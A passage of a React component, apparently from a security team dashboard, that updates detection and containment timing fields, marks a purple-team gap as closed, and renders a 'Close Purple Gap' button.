                            mttdSeconds: curr.blueBrief.mttdSeconds ?? 1.6,
                            mttcSeconds: curr.blueBrief.mttcSeconds ?? 3.2,
                          },
                          purpleBrief: {
                            ...curr.purpleBrief,
                            status: 'GAP_CLOSED',
                            verifiedAtUtc: nowUtc,
                          },
                        }));
                      }}
                      className="px-2 py-1 rounded bg-purple-950/70 hover:bg-purple-900/70 border border-purple-700 text-purple-200 font-semibold cursor-pointer"
                    >
                      Close Purple Gap
                    </button>
                  </div>
                </div>
              )}
            </div>
          );
        })}
      </div>
    </div>
  );
};

